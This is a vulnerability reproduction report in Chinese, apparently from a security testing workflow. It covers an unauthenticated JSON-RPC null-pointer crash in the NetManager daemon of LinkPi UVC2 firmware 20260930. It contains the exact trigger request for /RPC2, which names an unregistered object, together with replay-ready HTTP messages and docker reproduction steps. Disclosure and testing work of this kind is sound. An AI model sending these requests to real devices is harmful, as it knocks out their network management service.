# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi UVC2 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi UVC2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `libLinkBase.so.1.0.0`（sha256 `5ad6d9247934d9e55db3cab3fd04985cc6af5abecd744c58e896a7a29912156e`）的
    `JsonRPCServer::call`（UVC2 地址约 0x2e054）在 method 名未找到对象/方法的分支把结果指针写 0，
    随后在 0x2e260 处 `ldr r0,[sp,#0x90]; ldr r3,[r0]` 对空指针解引用。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权。
  - 与 Monitor 入口（`VULN-jsonrpc-null-deref-dos`，`/RPC6`）是同一个 `libLinkBase` 缺陷的两条入口；
    本条登记 NetManager（`/RPC2`）入口。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未知对象（本次 `rpcz_46c93ad0.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后同一 method 与基线 `net.getState` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`net.getState` → 200 JSON-RPC result（NetManager 注册了 `net` 对象；`gw` 为 `eth0`）。
  - 对照：`net.no_such_function_zz` → 200 JSON-RPC result（已知对象 + 未知函数不崩）。
  - 触发后：`net.getState` 再请求返回 502（daemon 已崩，容器内没有 app.sh 守护循环）；容器内 `/tmp/netmgr.log` 末尾为 `call func "no_such_function_zz" failed` 与 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`，`ps` 中不再有 NetManager 进程。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `e86d32cc412794c2fbc60e27b17481b4faa74e3cd2feb050ef627cf1cbb7eee8`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager：`. /etc/profile; /qemu-arm-static /link/bin/NetManager`。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC6`→7020 Monitor、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-uvc2-20260930.zip`（234,659,211 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-uvc2-20260930.zip`）
  - zip sha256：`4b87471838dbfabb3fe110121da93c09e67f09630673f18e54aba3f4280986c5`
  - `rootfs.ext4`（Android sparse ext4，462,552,336 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`a1d4012ab9fea5a5e3f5f2ac5d69a23cd0e917e6ffc5999fb3b7eefbc21b7338`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`8bea1af6e6010836c43f6123a09b91efed25f5065dd573a261049b1a1e2dbc4a`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4S 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/fac`、`link/config/led/`（UVC2 有此目录，ENC4S 无）、
    `link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/usr/nginx`、`/usr/php` **逐字节一致**
    （`NetManager` sha256 `5bb9f864c4892cf26bef3a009df2c72e6cdb046dd046953faa2a79f92c909a54`、
    `Monitor` `fce2a421838ab79d1615a8cffb8945983825fec7db376dd871825697d783e7a3`、
    `nginx` `07fcb15fee0e53fe461365d83c4f174a5c5daa6b3be8e232f799988300169c99`、
    `php-fpm` `b1f36ba34be0c9ba760af048c05e4d059fe732a46d4056e76a4758ea78f445fc`、
    `busybox` `79d3b22d0beeb40cbb2b5dc6a59b49b3c2ae014f4df1a7d0b8c0dd6b04d19224`）
    → 既有 20 条 VULN 的根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-uvc2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC4S 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `fac`/`model` 为 `UVC2`、`interfaceV` 为空（无 HDMI/SDI 视频输入口，
     `capability.encode.maxSize=4K`、`extraVo=VGA`）、`usb.name=["cam1","cam2"]`、`gpio.name=gpio12_5` /
     `gpio.mux=bspmm 0x10FF0114 0x1001` / `gpio.index=101`；`config.json` 为 10 条通道（2 条 `usb` cam1/cam2
     + 4 条 `net` + `file`/`colorKey`/`image`/`mix`，35349 字节）；`group.json` 的 `type` 为 `UVC2`；
     UVC2 有 `/link/config/led/`（灯板配置）；`netManager.json` 的 `gw` 为 `eth0`（与本次 PoC 基线回显一致）；
  3. BusyBox 同为 **v1.31.1**（`/bin/busybox` 与 ENC4S 二进制的 md5 相同 `066d45fa2b1af0e68f6b3cf1009264d3`）
     ——`tar` 拒绝 symlink 成员；
  4. `/link/bin/NetManager`、`/link/bin/Monitor` 与 ENC4S 同构建（sha256 相同，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC4S 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在本条 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（等价于真机 `init.sh` 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_uvc2_20260930 linkpi-uvc2:20260930
PORT=$(docker port linkpi_uvc2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_uvc2_20260930 /hostbin/busybox sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e62ebe0c05efc59a81cec93c43b46297; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_46c93ad0.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_46c93ad0.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-55f4f09597f7e9375eb6f06d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=2c7d93adebbc9f25831fa0778157962c; path=/
Location: /login.php
```
## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `e86d32cc412794c2fbc60e27b17481b4faa74e3cd2feb050ef627cf1cbb7eee8`
- nonce：`RV-55f4f09597f7e9375eb6f06d`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58032`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_46c93ad0.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 容器侧复核（非 HTTP 判据；本次运行容器实测）：触发后 `docker exec linkpi_uvc2_20260930 /hostbin/busybox sh -c 'ps -eo comm | grep -i NetManager'` 无输出（进程已退出）；`/tmp/netmgr.log` 末尾为 `call func "no_such_function_zz" failed` 与 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`。
- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；本条 PoC 未采集容器侧来源地址，报告中不作该判断。

## 6. 对照与判定标准

见 §5 检查项表：对照组 `net.no_such_function_zz`（已知对象 + 未知函数）保持 200 不崩，触发组（未知对象）使 `/RPC2` 后端退出并持续 502，同时 `GET /dashboard.php` 前后均 302（仅 RPC daemon 受影响）。HTTP 200 不单独作为成功依据，判定落在触发后的 502 与 daemon 进程退出。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端（`/RPC`、`/RPC3`..`/RPC5`、`/RPC7`..`/RPC9`）的崩溃面未逐个实测。
- 真机 `app.sh` 的 `start_monitor` 每 3 秒拉起 NetManager 的恢复窗口未实测。
- **扩展检索**：本轮是既有交付的条目补录，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同架构同根因交付：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 同架构同根因交付：`/Users/xuan/SEC/chat/linkpi_rec1_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 厂商固件：LinkPi UVC2 20260930（rootfs-uvc2-20260930.zip）。
